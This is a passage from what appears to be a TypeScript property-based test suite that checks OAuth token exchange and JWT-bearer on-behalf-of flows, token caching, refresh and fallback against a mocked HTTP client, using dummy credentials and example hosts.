import { expect } from "@effect/vitest";
import * as NodeCrypto from "@effect/platform-node/NodeCrypto";
import { property, tests } from "@executor-js/lab";
import { httpsOnlyUrlPolicy } from "@executor-js/utils/url-policy";
import {
  DeclarationInvalid,
  defineProvider,
  oauth2,
  object,
  secrets,
  string,
  type OAuth2Config,
} from "apps";
import {
  networkRefusalStatus,
  type HostAccounts,
  type OAuthSubjectTokenSource,
} from "apps/contracts";
import { Clock, Effect, Layer, Redacted, Result, Schema, Stream } from "effect";
import { HttpClient, HttpClientResponse } from "effect/http";
import { SqlClient } from "effect/sql";
import { pgliteLayer } from "fumadb-effect/pglite";
import { AccountSubjectInUse } from "../src/contracts/account.ts";
import { AppSlug } from "../src/contracts/app-slug.ts";
import {
  CurrentActor,
  SubjectAccountConsent,
  type ResourceLifecycle,
} from "../src/contracts/executor.ts";
import type { NewFormatRequirement } from "../src/contracts/new-format-accounts.ts";
import {
  OAuthReconnectRequired,
  OAuthRenewalFailed,
  OAuthSetupFailed,
  type OAuthOptions,
} from "../src/contracts/oauth.ts";
import { ProviderDefinition } from "../src/contracts/provider.ts";
import {
  AccountId,
  AppCodeId,
  AppId,
  HttpUrl,
  OwnerId,
  ProviderId,
} from "../src/contracts/shared.ts";
import { makeAccountConnections } from "../src/implementation/account-connections.ts";
import { makeAccounts } from "../src/implementation/accounts.ts";
import {
  credentialFetch,
  credentialKey,
  sealAccounts,
} from "../src/implementation/credential-handles.ts";
import { aesGcmCredentials } from "../src/implementation/credentials.ts";
import { database } from "../src/implementation/database.ts";
import { hostCrypto } from "../src/implementation/host-crypto.ts";
import { makeOAuth } from "../src/implementation/oauth.ts";
import {
  ACCESS_TOKEN_TYPE,
  JWT_BEARER_GRANT_TYPE,
  TOKEN_EXCHANGE_GRANT_TYPE,
} from "../src/implementation/oauth-protocol.ts";
import { makeExecutorStorage } from "../src/implementation/storage.ts";
import declarations from "./oauth-obo.verifies.ts";

const TEST_ENCRYPTION_KEY = Redacted.make("01".repeat(32));
const TEST_HANDLE_SECRET = "02".repeat(32);
const OWNER_A = Schema.decodeSync(OwnerId)("owner_a");
const OWNER_B = Schema.decodeSync(OwnerId)("owner_b");
const APP_A = Schema.decodeSync(AppId)("app_obo_a");
const APP_B = Schema.decodeSync(AppId)("app_obo_b");
const BROKER_APP_A = { id: APP_A, owner: OWNER_A } as const;
const CODE_A = Schema.decodeSync(AppCodeId)("code_obo_a");
const CODE_B = Schema.decodeSync(AppCodeId)("code_obo_b");
const START_TIME = 2_500_000_000_000;
const SECOND_MS = 1_000;
const MINUTE_MS = 60 * SECOND_MS;

const makeSteppingClock = (initialMs: number) => {
  let now = initialMs;
  const clock: Clock.Clock = {
    currentTimeMillisUnsafe: () => now,
    currentTimeMillis: Effect.sync(() => now),
    monotonicTimeNanosUnsafe: () => BigInt(now) * 1_000_000n,
    monotonicTimeNanos: Effect.sync(() => BigInt(now) * 1_000_000n),
    currentTimeNanosUnsafe: () => BigInt(now) * 1_000_000n,
    currentTimeNanos: Effect.sync(() => BigInt(now) * 1_000_000n),
    sleep: () => Effect.never,
  };
  return {
    clock,
    advanceMs: (ms: number) =>
      Effect.sync(() => {
        now += ms;
      }),
  };
};

interface RecordedRequest {
  readonly url: string;
  readonly method: string;
  readonly headers: Readonly<Record<string, string>>;
  readonly body: string;
  readonly form: Readonly<Record<string, string>>;
}

type MockResponder = (
  request: RecordedRequest,
) =>
  | Response
  | { readonly status: number; readonly body: unknown; readonly headers?: Record<string, string> };

const readRequestBody = (request: {
  readonly body:
    | { readonly _tag: "Empty" }
    | { readonly _tag: "Uint8Array"; readonly body: Uint8Array }
    | { readonly _tag: "Stream"; readonly stream: Stream.Stream<Uint8Array, unknown> }
    | { readonly _tag: "Raw"; readonly body: unknown }
    | { readonly _tag: "FormData"; readonly formData: FormData };
}): Effect.Effect<string> => {
  if (request.body._tag === "Empty") return Effect.succeed("");
  if (request.body._tag === "Uint8Array")
    return Effect.succeed(new TextDecoder().decode(request.body.body));
  if (request.body._tag === "Stream")
    return Stream.runCollect(request.body.stream).pipe(
      Effect.map((chunks) => {
        const total = chunks.reduce((sum, chunk) => sum + chunk.byteLength, 0);
        const merged = new Uint8Array(total);
        let offset = 0;
        for (const chunk of chunks) {
          merged.set(chunk, offset);
          offset += chunk.byteLength;
        }
        return new TextDecoder().decode(merged);
      }),
      Effect.orDie,
    );
  if (request.body._tag === "Raw") {
    const rawBody = request.body.body;
    if (typeof rawBody === "string") return Effect.succeed(rawBody);
    if (rawBody != null) return Effect.promise(() => new Response(rawBody as BodyInit).text());
  }
  return Effect.succeed("");
};

const jsonResponse = (
  body: unknown,
  status = 200,
  extraHeaders?: Record<string, string>,
): Response =>
  new Response(JSON.stringify(body), {
    status,
    headers: { "content-type": "application/json", ...extraHeaders },
  });

const makeMockHttpClient = (responder: MockResponder) => {
  const recorded: Array<RecordedRequest> = [];
  const client = HttpClient.make((request, url) =>
    Effect.gen(function* () {
      const body = yield* readRequestBody(request);
      const headers: Record<string, string> = {};
      for (const [key, value] of Object.entries(request.headers)) {
        if (typeof value === "string") headers[key.toLowerCase()] = value;
      }
      const bodyContentType =
        "contentType" in request.body && typeof request.body.contentType === "string"
          ? request.body.contentType
          : "";
      const contentType = headers["content-type"] ?? bodyContentType;
      const form: Record<string, string> = {};
      if (
        contentType.includes("application/x-www-form-urlencoded") ||
        (request.method === "POST" && body.includes("="))
      ) {
        for (const [k, v] of new URLSearchParams(body).entries()) form[k] = v;
      }
      const entry: RecordedRequest = {
        url: url.toString(),
        method: request.method,
        headers,
        body,
        form,
      };
      recorded.push(entry);
      const result = responder(entry);
      const webResponse =
        result instanceof Response
          ? result
          : jsonResponse(result.body, result.status, result.headers);
      return HttpClientResponse.fromWeb(request, webResponse);
    }),
  );
  return { client, recorded };
};

const toProviderDefinition = (
  name: string,
  auth: Readonly<
    Record<string, OAuth2Config | { readonly kind: "secrets"; readonly fields: readonly string[] }>
  >,
): ProviderDefinition => {
  const methods: Record<string, unknown> = {};
  const declaredAuth: Record<string, unknown> = {};
  for (const [key, config] of Object.entries(auth)) {
    if (!("kind" in config)) {
      const method = oauth2(config);
      methods[key] = method;
      declaredAuth[key] = {
        type: "oauth2",
        ...method.config,
        response: {
          type: "object",
          properties: { access_token: { type: "string" } },
          required: ["access_token"],
          additionalProperties: false,
        },
        request: [
          {
            in: "header",
            name: "authorization",
            value: ["Bearer ", { field: "access_token" }],
          },
        ],
      };
    } else {
      const fieldSchemas = Object.fromEntries(config.fields.map((field) => [field, string()]));
      const method = secrets({ label: "Token", fields: object(fieldSchemas) });
      methods[key] = method;
      declaredAuth[key] = {
        type: "secrets",
        label: "Token",
        fields: {
          type: "object",
          properties: Object.fromEntries(config.fields.map((field) => [field, { type: "string" }])),
          required: [...config.fields],
        },
      };
    }
  }
  const declared = defineProvider({
    name,
    hosts: ["api.downstream.example"],
    auth: methods as never,
  });
  return Schema.decodeUnknownSync(ProviderDefinition)({
    name: declared.name,
    hosts: ["api.downstream.example"],
    auth: declaredAuth,
  });
};

const baseLayer = Layer.mergeAll(
  pgliteLayer({}),
  NodeCrypto.layerSecureRandom,
  NodeCrypto.layerDigest,
);

const setupDb = Effect.gen(function* () {
  const ctx = yield* Layer.build(baseLayer);
  return yield* Effect.gen(function* () {
    const sql = yield* SqlClient.SqlClient;
    const storage = yield* makeExecutorStorage({ provider: "postgresql" });
    yield* storage.migrate;
    const db = database(storage);
    const credentials = yield* aesGcmCredentials(TEST_ENCRYPTION_KEY, globalThis.crypto);
    const crypto = yield* hostCrypto;
    return { sql, db, credentials, crypto };
  }).pipe(Effect.provide(ctx));
});

type SharedDb = Effect.Success<typeof setupDb>;

const resetDb = (shared: SharedDb) =>
  shared.sql
    .unsafe(
      "TRUNCATE TABLE executor_oauth_grants, executor_oauth_attempts, executor_account_connections, executor_accounts, executor_oauth_clients, executor_apps, executor_providers CASCADE",
    )
    .unprepared.pipe(Effect.asVoid);

const withHarness = <A, E, R>(
  shared: SharedDb,
  options: {
    readonly responder: MockResponder;
    readonly resolveSubjectToken?: OAuthOptions["resolveSubjectToken"];
    readonly trustedSubjectTokenEndpoints?: OAuthOptions["trustedSubjectTokenEndpoints"];
  },
  fn: (harness: {
    readonly oauth: ReturnType<typeof makeOAuth>;
    readonly accounts: ReturnType<typeof makeAccounts>;
    readonly connections: ReturnType<typeof makeAccountConnections>;
    readonly recorded: ReadonlyArray<RecordedRequest>;
    readonly advanceMs: (ms: number) => Effect.Effect<void>;
    readonly registerRequirement: (input: {
      readonly app?: AppId;
      readonly slot: string;
      readonly providerId: string;
      readonly definition: ProviderDefinition;
    }) => Effect.Effect<ProviderId, unknown>;
    readonly connectSecretsAccount: (input: {
      readonly owner?: OwnerId;
      readonly app?: AppId;
      readonly slot: string;
      readonly method?: string;
      readonly fields: Record<string, string>;
    }) => Effect.Effect<{ readonly id: AccountId }, unknown>;
    readonly connectOAuthAccount: (input: {
      readonly owner?: OwnerId;
      readonly app?: AppId;
      readonly slot: string;
      readonly method: string;
      readonly clientId: string;
      readonly clientSecret: string;
      readonly subjectAccount?: AccountId;
      readonly subjectToken?: string;
      readonly reconnectAccount?: AccountId;
      readonly browserConsent?: boolean;
    }) => Effect.Effect<
      Effect.Success<ReturnType<ReturnType<typeof makeOAuth>["connections"]["startOAuth"]>>,
      unknown
    >;
    readonly connectAuthorizationCodeAccount: (input: {
      readonly owner?: OwnerId;
      readonly app?: AppId;
      readonly slot: string;
      readonly method: string;
      readonly clientId: string;
      readonly clientSecret: string;
    }) => Effect.Effect<{ readonly id: AccountId }, unknown>;
    readonly readRawCredentials: (
      accountId: AccountId,
    ) => Effect.Effect<Readonly<Record<string, unknown>> | undefined, unknown>;
  }) => Effect.Effect<A, E, R>,
) => {
  const stepping = makeSteppingClock(START_TIME);
  return Effect.gen(function* () {
    yield* resetDb(shared);

    const { db, credentials, crypto } = shared;
    const { client: httpClient, recorded } = makeMockHttpClient(options.responder);

    const requirements = new Map<string, NewFormatRequirement>();
    const links = new Set<string>();
    const reqKey = (app: AppId, name: string) => `${app}:${name}`;
    const linkKey = (app: AppId, account: AccountId) => `${app}:${account}`;

    const lifecycle: ResourceLifecycle = {
      userLinks: () => Effect.succeed([]),
      appLinks: () => Effect.succeed([]),
      sourceActorLost: () => Effect.void,
      appResolving: (_app, accounts, appUses) =>
        Effect.succeed(
          new Set([...accounts.map((a) => a.id), ...appUses.map((u) => u.account.id)]),
        ),
      appsResolving: (_owner, apps) =>
        Effect.succeed(
          apps.map((app) =>
            Result.succeed(
              new Set([...app.accounts.map((a) => a.id), ...app.appUses.map((u) => u.account.id)]),
            ),
          ),
        ),
      removalResolving: (_app, accounts, appUses) =>
        Effect.succeed(
          new Set([...accounts.map((a) => a.id), ...appUses.map((u) => u.account.id)]),
        ),
      accountsResolving: (accounts) => Effect.succeed(new Set(accounts.map((a) => a.id))),
      connectionCompleting: () => Effect.void,
      appCreated: () => Effect.void,
      appRemoving: () => Effect.void,
      appAccountConnected: () => Effect.void,
      accountCreated: () => Effect.void,
      accountRemoving: () => Effect.void,
      newFormatAccounts: {
        requirement: (app, name) => Effect.succeed(requirements.get(reqKey(app.id, name)) ?? null),
        connected: ({ app, account }) =>
          Effect.sync(() => {
            links.add(linkKey(app.id, account.id));
          }),
        linked: (app, account) => Effect.succeed(links.has(linkKey(app.id, account))),
      },
    };

    const accounts = makeAccounts(db, credentials, crypto, lifecycle);
    const connections = makeAccountConnections(db, credentials, crypto, lifecycle);
    const oauth = makeOAuth(
      db,
      credentials,
      crypto,
      {
        httpClient,
        clientName: "Executor Test",
        urlPolicy: httpsOnlyUrlPolicy,
        ...(options.resolveSubjectToken === undefined
          ? {}
          : { resolveSubjectToken: options.resolveSubjectToken }),
        ...(options.trustedSubjectTokenEndpoints === undefined
          ? {}
          : { trustedSubjectTokenEndpoints: options.trustedSubjectTokenEndpoints }),
      },
      lifecycle,
    );

    const nowDate = new Date(START_TIME);
    yield* db.create("apps", {
      id: APP_A,
      code: CODE_A,
      repository: null,
      owner: OWNER_A,
      name: "OBO App A",
      activeDeployment: null,
      copiedFrom: null,
      createdAt: nowDate,
      slug: Schema.decodeSync(AppSlug)("obo-app-a"),
    });
    yield* db.create("apps", {
      id: APP_B,
      code: CODE_B,
      repository: null,
      owner: OWNER_B,
      name: "OBO App B",
      activeDeployment: null,
      copiedFrom: null,
      createdAt: nowDate,
      slug: Schema.decodeSync(AppSlug)("obo-app-b"),
    });

    const registerRequirement = (input: {
      readonly app?: AppId;
      readonly slot: string;
      readonly providerId: string;
      readonly definition: ProviderDefinition;
    }) =>
      Effect.gen(function* () {
        const provider = Schema.decodeSync(ProviderId)(
          input.providerId.startsWith("prv_") ? input.providerId : `prv_${input.providerId}`,
        );
        const existing = yield* db.findFirst("providers", {
          where: (b) => b("id", "=", provider),
        });
        if (existing === null) {
          yield* db.create("providers", {
            id: provider,
            definition: input.definition,
          });
        }
        requirements.set(reqKey(input.app ?? APP_A, input.slot), {
          scope: "app",
          provider,
          definition: input.definition,
        });
        return provider;
      });

    const connectSecretsAccount = (input: {
      readonly owner?: OwnerId;
      readonly app?: AppId;
      readonly slot: string;
      readonly method?: string;
      readonly fields: Record<string, string>;
    }) =>
      Effect.gen(function* () {
        const owner = input.owner ?? OWNER_A;
        const app = input.app ?? APP_A;
        const conn = yield* connections.create({
          owner,
          target: { app, requirement: input.slot },
        });
        return yield* connections.submit({
          connection: conn.id,
          owner,
          method: input.method ?? "token",
          fields: Redacted.make(input.fields),
        });
      });

    const connectOAuthAccount = (input: {
      readonly owner?: OwnerId;
      readonly app?: AppId;
      readonly slot: string;
      readonly method: string;
      readonly clientId: string;
      readonly clientSecret: string;
      readonly subjectAccount?: AccountId;
      readonly subjectToken?: string;
      readonly reconnectAccount?: AccountId;
      readonly browserConsent?: boolean;
    }) =>
      Effect.gen(function* () {
        const owner = input.owner ?? OWNER_A;
        const app = input.app ?? APP_A;
        const conn = yield* connections.create({
          owner,
          target: { app, requirement: input.slot },
          ...(input.reconnectAccount === undefined ? {} : { account: input.reconnectAccount }),
        });
        return yield* oauth.connections
          .startOAuth({
            connection: conn.id,
            owner,
            method: input.method,
            client: {
              clientId: input.clientId,
              clientSecret: Redacted.make(input.clientSecret),
            },
            ...(input.subjectAccount === undefined ? {} : { subjectAccount: input.subjectAccount }),
            ...(input.subjectToken === undefined
              ? {}
              : { subjectToken: Redacted.make(input.subjectToken) }),
          })
          .pipe(Effect.provideService(SubjectAccountConsent, input.browserConsent ?? true));
      });

    const connectAuthorizationCodeAccount = (input: {
      readonly owner?: OwnerId;
      readonly app?: AppId;
      readonly slot: string;
      readonly method: string;
      readonly clientId: string;
      readonly clientSecret: string;
    }) =>
      Effect.gen(function* () {
        const owner = input.owner ?? OWNER_A;
        const app = input.app ?? APP_A;
        const redirectUri = HttpUrl.make("https://executor.example/oauth/callback");
        const conn = yield* connections.create({
          owner,
          target: { app, requirement: input.slot },
        });
        const started = yield* oauth.connections.startOAuth({
          connection: conn.id,
          owner,
          method: input.method,
          redirectUri,
          client: {
            clientId: input.clientId,
            clientSecret: Redacted.make(input.clientSecret),
          },
        });
        if (started.status !== "redirect") {
          return yield* Effect.die(new Error(`expected redirect, got ${started.status}`));
        }
        const state = new URL(started.authorizationUrl).searchParams.get("state");
        if (state === null) {
          return yield* Effect.die(new Error("missing state parameter in authorizationUrl"));
        }
        const callbackUrl = HttpUrl.make(
          `${redirectUri}?code=auth_code_1&state=${encodeURIComponent(state)}`,
        );
        return yield* oauth.connections.completeOAuth({
          connection: conn.id,
          owner,
          callbackUrl: Redacted.make(callbackUrl),
        });
      });

    const readRawCredentials = (accountId: AccountId) =>
      Effect.gen(function* () {
        const row = yield* db.findFirst("accounts", {
          where: (b) => b("id", "=", accountId),
        });
        if (row === null) return undefined;
        const decrypted = yield* credentials.decrypt(
          accountId,
          Redacted.make(row.encryptedCredentials),
        );
        return Redacted.value(decrypted);
      });

    return yield* fn({
      oauth,
      accounts,
      connections,
      recorded,
      advanceMs: stepping.advanceMs,
      registerRequirement,
      connectSecretsAccount,
      connectOAuthAccount,
      connectAuthorizationCodeAccount,
      readRawCredentials,
    });
  }).pipe(Effect.provideService(Clock.Clock, stepping.clock));
};

tests(declarations, {
  "token-exchange-and-caching": property(
    {
      returnsRefreshToken: Schema.Boolean,
      authMethod: Schema.Literals(["client_secret_basic", "client_secret_post"]),
      customTokenTypes: Schema.Boolean,
      serverExpiresIn: Schema.Literals([86400, 7200, 0]),
    },
    ({ returnsRefreshToken, authMethod, customTokenTypes, serverExpiresIn }, { setup }) =>
      Effect.gen(function* () {
        let upstreamCounter = 0;
        let downstreamCounter = 0;
        let rejectRefreshToken = false;
        let transientExchangeFailure = false;
        let issueRefreshTokenOnExchange = returnsRefreshToken;
        const upstreamTokenUrl = "https://idp.example/oauth/token";
        const downstreamTokenUrl = "https://auth.downstream.example/oauth/token";

        const responder: MockResponder = (req) => {
          if (req.url === upstreamTokenUrl) {
            upstreamCounter += 1;
            return {
              status: 200,
              body: {
                access_token: `upstream_tok_${upstreamCounter}`,
                token_type: "Bearer",
                expires_in: 600,
              },
            };
          }
          if (req.url === downstreamTokenUrl) {
            if (req.form["grant_type"] === "refresh_token" && rejectRefreshToken) {
              return {
                status: 400,
                body: { error: "invalid_grant", error_description: "refresh token revoked" },
              };
            }
            if (req.form["grant_type"] !== "refresh_token" && transientExchangeFailure) {
              return {
                status: 503,
                body: { error: "temporarily_unavailable" },
              };
            }
            downstreamCounter += 1;
            if (req.form["grant_type"] === "refresh_token") {
              return {
                status: 200,
                body: {
                  access_token: `downstream_refreshed_${downstreamCounter}`,
                  token_type: "Bearer",
                  refresh_token: `rt_downstream_${downstreamCounter}`,
                  expires_in: 1800,
                },
              };
            }
            return {
              status: 200,
              body: {
                access_token: `downstream_exchanged_${downstreamCounter}`,
                token_type: "Bearer",
                ...(issueRefreshTokenOnExchange
                  ? { refresh_token: `rt_downstream_${downstreamCounter}` }
                  : {}),
                ...(serverExpiresIn > 0 ? { expires_in: serverExpiresIn } : {}),
              },
            };
          }
          return { status: 404, body: { error: "not_found" } };
        };

        yield* withHarness(setup, { responder }, (h) =>
          Effect.gen(function* () {
            const upstreamDef = toProviderDefinition("upstream-idp", {
              machine: {
                grant: "client_credentials",
                tokenUrl: upstreamTokenUrl,
                tokenEndpointAuthMethod: "client_secret_basic",
                scopes: ["idp:read"],
              },
            });
            const subjectTokenType = customTokenTypes
              ? "urn:ietf:params:oauth:token-type:id_token"
              : undefined;
            const requestedTokenType = customTokenTypes
              ? "urn:ietf:params:oauth:token-type:jwt"
              : undefined;
            const downstreamDef = toProviderDefinition("downstream-api", {
              obo: {
                grant: "token_exchange",
                tokenUrl: downstreamTokenUrl,
                scopes: ["api:read", "api:write"],
                subjectTokenSource: { type: "account" },
                tokenEndpointAuthMethod: authMethod,
                audience: "https://api.downstream.example",
                resource: "https://api.downstream.example/v1",
                ...(subjectTokenType === undefined ? {} : { subjectTokenType }),
                ...(requestedTokenType === undefined ? {} : { requestedTokenType }),
              },
            });

            yield* h.registerRequirement({
              slot: "upstream",
              providerId: "upstream-idp",
              definition: upstreamDef,
            });
            yield* h.registerRequirement({
              slot: "downstream",
              providerId: "downstream-api",
              definition: downstreamDef,
            });

            const upstreamStarted = yield* h.connectOAuthAccount({
              slot: "upstream",
              method: "machine",
              clientId: "up-client",
              clientSecret: "up-secret-super-private",
            });
            expect(upstreamStarted.status).toBe("completed");
            if (upstreamStarted.status !== "completed") return;
            const upstreamId = upstreamStarted.account.id;

            const beforeExchange = yield* Clock.currentTimeMillis;
            const oboStarted = yield* h.connectOAuthAccount({
              slot: "downstream",
              method: "obo",
              clientId: "obo-client",
              clientSecret: "obo-secret-super-private",
              subjectAccount: upstreamId,
            });
            expect(oboStarted.status).toBe("completed");
            if (oboStarted.status !== "completed") return;
            const oboId = oboStarted.account.id;

            const exchangeReq = h.recorded.find((r) => r.url === downstreamTokenUrl);
            expect(exchangeReq).toBeDefined();
            expect(exchangeReq?.form["grant_type"]).toBe(TOKEN_EXCHANGE_GRANT_TYPE);
            expect(exchangeReq?.form["subject_token"]).toBe("upstream_tok_1");
            expect(exchangeReq?.form["subject_token_type"]).toBe(
              subjectTokenType ?? ACCESS_TOKEN_TYPE,
            );
            expect(exchangeReq?.form["audience"]).toBe("https://api.downstream.example");
            expect(exchangeReq?.form["resource"]).toBe("https://api.downstream.example/v1");
            expect(exchangeReq?.form["scope"]).toBe("api:read api:write");
            if (requestedTokenType !== undefined) {
              expect(exchangeReq?.form["requested_token_type"]).toBe(requestedTokenType);
            } else {
              expect(exchangeReq?.form["requested_token_type"]).toBeUndefined();
            }
            if (authMethod === "client_secret_basic") {
              expect(exchangeReq?.headers["authorization"]).toMatch(/^Basic /u);
              expect(exchangeReq?.form["client_secret"]).toBeUndefined();
            } else {
              expect(exchangeReq?.form["client_id"]).toBe("obo-client");
              expect(exchangeReq?.form["client_secret"]).toBe("obo-secret-super-private");
            }

            const storedFields = yield* h.readRawCredentials(oboId);
            expect(storedFields).toEqual({ access_token: "downstream_exchanged_1" });

            const callsBeforeCacheHit = h.recorded.length;
            const resolved1 = yield* h.oauth.brokeredAccounts.resolve({
              app: BROKER_APP_A,
              account: oboId,
            });
            expect(h.recorded.length).toBe(callsBeforeCacheHit);
            expect(Redacted.value(resolved1.fields)).toEqual({
              access_token: "downstream_exchanged_1",
            });
            expect(resolved1.expiresAt).toBeDefined();
            expect(resolved1.expiresAt!).toBeLessThanOrEqual(beforeExchange + 60 * MINUTE_MS);
            expect(resolved1.expiresAt!).toBeGreaterThanOrEqual(
              beforeExchange + 60 * MINUTE_MS - SECOND_MS,
            );

            yield* h.advanceMs(61 * MINUTE_MS);
            const resolved2 = yield* h.oauth.brokeredAccounts.resolve({
              app: BROKER_APP_A,
              account: oboId,
            });

            if (returnsRefreshToken) {
              expect(Redacted.value(resolved2.fields)).toEqual({
                access_token: "downstream_refreshed_2",
              });
              const lastReq = h.recorded.at(-1);
              expect(lastReq?.url).toBe(downstreamTokenUrl);
              expect(lastReq?.form["grant_type"]).toBe("refresh_token");
              expect(lastReq?.form["refresh_token"]).toBe("rt_downstream_1");

              rejectRefreshToken = true;
              transientExchangeFailure = true;
              issueRefreshTokenOnExchange = false;
              yield* h.advanceMs(31 * MINUTE_MS);
              const transientFallback = yield* Effect.flip(
                h.oauth.brokeredAccounts.resolve({
                  app: BROKER_APP_A,
                  account: oboId,
                }),
              );
              expect(transientFallback).toBeInstanceOf(OAuthRenewalFailed);

              const refreshCountAfterTransient = h.recorded.filter(
                (r) => r.url === downstreamTokenUrl && r.form["grant_type"] === "refresh_token",
              ).length;
              transientExchangeFailure = false;
              const resolved3 = yield* h.oauth.brokeredAccounts.resolve({
                app: BROKER_APP_A,
                account: oboId,
              });
              expect(Redacted.value(resolved3.fields)).toEqual({
                access_token: "downstream_exchanged_3",
              });
              expect(upstreamCounter).toBe(2);
              const refreshCountAfterRecovery = h.recorded.filter(
                (r) => r.url === downstreamTokenUrl && r.form["grant_type"] === "refresh_token",
              ).length;
              expect(refreshCountAfterRecovery).toBe(refreshCountAfterTransient);
              const fallbackReq = h.recorded.at(-1);
              expect(fallbackReq?.url).toBe(downstreamTokenUrl);
              expect(fallbackReq?.form["grant_type"]).toBe(TOKEN_EXCHANGE_GRANT_TYPE);
              expect(fallbackReq?.form["subject_token"]).toBe("upstream_tok_2");

              yield* h.advanceMs(61 * MINUTE_MS);
              const resolved4 = yield* h.oauth.brokeredAccounts.resolve({
                app: BROKER_APP_A,
                account: oboId,
              });
              expect(Redacted.value(resolved4.fields)).toEqual({
                access_token: "downstream_exchanged_4",
              });
              const refreshCountAfterNext = h.recorded.filter(
                (r) => r.url === downstreamTokenUrl && r.form["grant_type"] === "refresh_token",
              ).length;
              expect(refreshCountAfterNext).toBe(refreshCountAfterTransient);
            } else {
              expect(Redacted.value(resolved2.fields)).toEqual({
                access_token: "downstream_exchanged_2",
              });
              const lastReq = h.recorded.at(-1);
              expect(lastReq?.url).toBe(downstreamTokenUrl);
              expect(lastReq?.form["grant_type"]).toBe(TOKEN_EXCHANGE_GRANT_TYPE);
              expect(lastReq?.form["subject_token"]).toBe("upstream_tok_2");
              expect(upstreamCounter).toBe(2);
            }
          }),
        );
      }),
    { setup: setupDb, runs: 10 },
  ),

  "jwt-bearer-and-subject-sources": property(
    {
      sourceType: Schema.Literals(["account_access_token", "account_id_token", "self", "host"]),
      includeRequestedTokenUse: Schema.Boolean,
    },
    ({ sourceType, includeRequestedTokenUse }, { setup }) =>
      Effect.gen(function* () {
        const upstreamAuthorizeUrl = "https://idp.example/oauth/authorize";
        const upstreamTokenUrl = "https://idp.example/oauth/token";
        const entraTokenUrl = "https://login.entra.example/oauth2/v2.0/token";
        const isAccountSource =
          sourceType === "account_access_token" || sourceType === "account_id_token";
        const isIdTokenSource = sourceType === "account_id_token";
        const expectedSubjectToken = (n: number) =>
          isIdTokenSource ? `upstream_oidc_id_token_${n}` : `upstream_jwt_${n}`;
        let upstreamCounter = 0;
        let downstreamCounter = 0;
        let rejectFirstAssertionOnRenewal = isAccountSource;
        let rejectSecondAssertionWithinWindow = false;
        let omitIdTokenOnNextUpstreamRefresh = false;
        let hostSubjectCounter = 0;
        let observedActor: string | undefined;
        let observedTokenEndpoint: string | undefined;

        const responder: MockResponder = (req) => {
          if (req.url === upstreamTokenUrl) {
            upstreamCounter += 1;
            const includeIdToken = isIdTokenSource && !omitIdTokenOnNextUpstreamRefresh;
            return {
              status: 200,
              body: {
                access_token: `upstream_jwt_${upstreamCounter}`,
                ...(includeIdToken
                  ? { id_token: `upstream_oidc_id_token_${upstreamCounter}` }
                  : {}),
                ...(isIdTokenSource ? { refresh_token: `upstream_rt_${upstreamCounter}` } : {}),
                token_type: "Bearer",
                expires_in: 3600,
              },
            };
          }
          if (req.url === entraTokenUrl) {
            if (req.form["grant_type"] === "refresh_token") {
              return {
                status: 400,
                body: { error: "invalid_grant", error_description: "refresh token expired" },
              };
            }
            if (
              rejectFirstAssertionOnRenewal &&
              downstreamCounter >= 1 &&
              req.form["assertion"] === expectedSubjectToken(1)
            ) {
              rejectFirstAssertionOnRenewal = false;
              return {
                status: 400,
                body: { error: "invalid_grant", error_description: "assertion expired" },
              };
            }
            if (
              rejectSecondAssertionWithinWindow &&
              req.form["assertion"] === expectedSubjectToken(2)
            ) {
              return {
                status: 400,
                body: { error: "invalid_grant", error_description: "assertion still rejected" },
              };
            }
            downstreamCounter += 1;
            return {
              status: 200,
              body: {
                access_token: `entra_obo_${downstreamCounter}`,
                token_type: "Bearer",
                ...(sourceType === "self" && downstreamCounter === 1
                  ? { refresh_token: "rt_self_revoked_later" }
                  : {}),
                expires_in: 1200,
              },
            };
          }
          return { status: 404, body: { error: "not_found" } };
        };

        const resolveSubjectToken: OAuthOptions["resolveSubjectToken"] = (input) =>
          Effect.sync(() => {
            observedActor = input.actor;
            observedTokenEndpoint = input.tokenEndpoint;
            hostSubjectCounter += 1;
            return Redacted.make(`host_subject_jwt_${hostSubjectCounter}`);
          });

        yield* withHarness(setup, { responder, resolveSubjectToken }, (h) =>
          Effect.gen(function* () {
            const upstreamDef = isIdTokenSource
              ? toProviderDefinition("upstream-idp-oidc", {
                  browser: {
                    grant: "authorization_code",
                    authorizationUrl: upstreamAuthorizeUrl,
                    tokenUrl: upstreamTokenUrl,
                    tokenEndpointAuthMethod: "client_secret_basic",
                    scopes: ["openid", "offline_access"],
                  },
                })
              : toProviderDefinition("upstream-idp", {
                  machine: {
                    grant: "client_credentials",
                    tokenUrl: upstreamTokenUrl,
                    tokenEndpointAuthMethod: "client_secret_basic",
                    scopes: ["openid"],
                  },
                });
            const subjectTokenSource: OAuthSubjectTokenSource =
              sourceType === "account_access_token"
                ? { type: "account", field: "access_token" }
                : sourceType === "account_id_token"
                  ? { type: "account", field: "id_token" }
                  : sourceType === "self"
                    ? { type: "self" }
                    : { type: "host" };

            const entraDef = toProviderDefinition("downstream-entra", {
              obo: {
                grant: "jwt_bearer",
                tokenUrl: entraTokenUrl,
                tokenEndpointAuthMethod: "client_secret_post",
                scopes: ["https://graph.example/.default"],
                subjectTokenSource,
                ...(includeRequestedTokenUse ? { requestedTokenUse: "on_behalf_of" as const } : {}),
              },
            });

            yield* h.registerRequirement({
              slot: "upstream",
              providerId: isIdTokenSource ? "upstream-idp-oidc" : "upstream-idp",
              definition: upstreamDef,
            });
            yield* h.registerRequirement({
              slot: "entra",
              providerId: "downstream-entra",
              definition: entraDef,
            });

            let subjectAccount: AccountId | undefined;
            if (sourceType === "account_id_token") {
              const up = yield* h.connectAuthorizationCodeAccount({
                slot: "upstream",
                method: "browser",
                clientId: "up-id",
                clientSecret: "up-sec",
              });
              subjectAccount = up.id;
              const rawUpstream = yield* h.readRawCredentials(up.id);
              expect(rawUpstream).toEqual({ access_token: "upstream_jwt_1" });
              expect(rawUpstream?.["id_token"]).toBeUndefined();
              const resolvedUpstream = yield* h.oauth.brokeredAccounts.resolve({
                app: BROKER_APP_A,
                account: up.id,
              });
              expect(Redacted.value(resolvedUpstream.fields)).toEqual({
                access_token: "upstream_jwt_1",
              });
              expect(Redacted.value(resolvedUpstream.fields)["id_token"]).toBeUndefined();
            } else if (sourceType === "account_access_token") {
              const up = yield* h.connectOAuthAccount({
                slot: "upstream",
                method: "machine",
                clientId: "up-id",
                clientSecret: "up-sec",
              });
              expect(up.status).toBe("completed");
              if (up.status !== "completed") return;
              subjectAccount = up.account.id;
            }

            const started = yield* h
              .connectOAuthAccount({
                slot: "entra",
                method: "obo",
                clientId: "entra-client",
                clientSecret: "entra-secret",
                ...(subjectAccount === undefined ? {} : { subjectAccount }),
